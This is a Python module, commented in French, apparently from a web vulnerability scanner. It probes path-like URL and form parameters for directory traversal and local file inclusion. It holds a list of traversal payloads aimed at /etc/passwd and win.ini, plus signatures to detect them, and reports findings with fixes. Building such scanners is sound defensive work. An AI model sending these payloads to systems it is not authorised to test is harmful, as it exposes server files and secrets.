"""Traversée de répertoire / inclusion de fichier local (LFI).

Sondes en LECTURE SEULE sur les paramètres qui ressemblent à des chemins de fichier.
On tente de lire des fichiers système inoffensifs et universels (/etc/passwd, win.ini) et on
cherche leur signature dans la réponse. Aucune écriture, aucune suppression, uniquement des GET.
"""
from __future__ import annotations

import re
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from ..models import Finding

CAT = "Traversée de répertoire / LFI"

# Paramètres susceptibles de désigner un fichier ou un chemin.
PATH_HINTS = ("file", "path", "page", "doc", "document", "template", "tpl", "include", "inc", "load",
              "read", "dir", "folder", "download", "filename", "name", "view", "item", "content",
              "style", "theme", "lang", "locale", "img", "image", "pdf", "report", "attachment")

# Charges non destructives (lecture seule).
PAYLOADS = [
    "../../../../../../../../etc/passwd",
    "....//....//....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini",
]
SIGNATURES = [
    (re.compile(r"root:.*?:0:0:", re.S), "/etc/passwd"),
    (re.compile(r"\[(extensions|fonts|mci extensions)\]", re.I), "win.ini"),
    (re.compile(r"; for 16-bit app support", re.I), "win.ini"),
]


def _with_param(url: str, name: str, value: str) -> str:
    p = urlparse(url)
    q = [(k, (value if k == name else v)) for k, v in parse_qsl(p.query, keep_blank_values=True)]
    if name not in dict(q):
        q.append((name, value))
    return urlunparse(p._replace(query=urlencode(q, safe="/.%\\")))


def _targets(ctx, limit: int):
    out, seen = [], set()
    for url in list(dict.fromkeys(ctx.visited + list(ctx.pages))):
        p = urlparse(url)
        for k, v in parse_qsl(p.query, keep_blank_values=True):
            looks = any(h in k.lower() for h in PATH_HINTS) or "/" in v or "." in v
            key = (p.path, k)
            if looks and key not in seen:
                seen.add(key)
                out.append((url, k))
    for form in ctx.forms:
        if form.get("method") != "get" or not ctx.client.in_scope(form.get("action_url", "")):
            continue
        base = form["action_url"]
        for i in form["inputs"]:
            name = i.get("name", "")
            if not name or i.get("type") in ("submit", "button", "file", "password"):
                continue
            if any(h in name.lower() for h in PATH_HINTS):
                key = (urlparse(base).path, name)
                if key not in seen:
                    seen.add(key)
                    p = urlparse(base)
                    q = dict(parse_qsl(p.query)) | {i2["name"]: (i2.get("value") or "1")
                                                    for i2 in form["inputs"] if i2.get("name")}
                    out.append((urlunparse(p._replace(query=urlencode(q))), name))
    return out[:limit]


def run(ctx) -> list[Finding]:
    out: list[Finding] = []
    limit = int(ctx.options.get("max_params", 40))
    targets = _targets(ctx, limit)
    reported = set()
    for url, param in targets:
        path = urlparse(url).path
        if (path, param) in reported:
            continue
        for payload in PAYLOADS:
            try:
                r = ctx.client.get(_with_param(url, param, payload))
            except Exception:
                continue
            hit = next(((sig, label) for sig, label in SIGNATURES if sig.search(r.text)), None)
            if not hit:
                continue
            sig, label = hit
            # Vérifie que la valeur de base ne contient pas déjà la signature (évite les faux positifs).
            try:
                baseline = ctx.client.get(url).text
            except Exception:
                baseline = ""
            if sig.search(baseline):
                break
            reported.add((path, param))
            m = sig.search(r.text)
            snippet = r.text[max(0, m.start() - 20): m.end() + 120] if m else ""
            out.append(Finding("TRAV-LFI", f"Traversée de répertoire / LFI (paramètre « {param} »)", "critical", CAT,
                               f"Le paramètre « {param} » permet de lire un fichier arbitraire du serveur : la réponse "
                               f"contient le contenu de {label}. Un attaquant peut lire du code source, des fichiers de "
                               "configuration et des secrets, voire exécuter du code (LFI vers RCE via journaux ou wrappers).",
                               "Ne jamais construire un chemin de fichier à partir d'une entrée utilisateur : utiliser une "
                               "liste blanche d'identifiants, interdire « .. » et « / », et canoniser le chemin (realpath) "
                               "en vérifiant qu'il reste dans le dossier autorisé.",
                               evidence=f"{param}={payload}\n{snippet.strip()}", url=r.url,
                               references=["https://owasp.org/www-community/attacks/Path_Traversal",
                                           "https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html"]))
            break

    out.append(Finding("TRAV-SUMMARY", "Couverture du test de traversée de répertoire", "info", CAT,
                       f"{len(targets)} paramètre(s) ressemblant à un chemin testé(s) en lecture seule (/etc/passwd, win.ini). "
                       "Les tests de wrappers PHP, de troncature et en aveugle ne sont pas couverts ; utilisez nuclei/ZAP pour aller plus loin.",
                       evidence="\n".join(f"{urlparse(u).path} ?{p}" for u, p in targets[:30])))
    return out
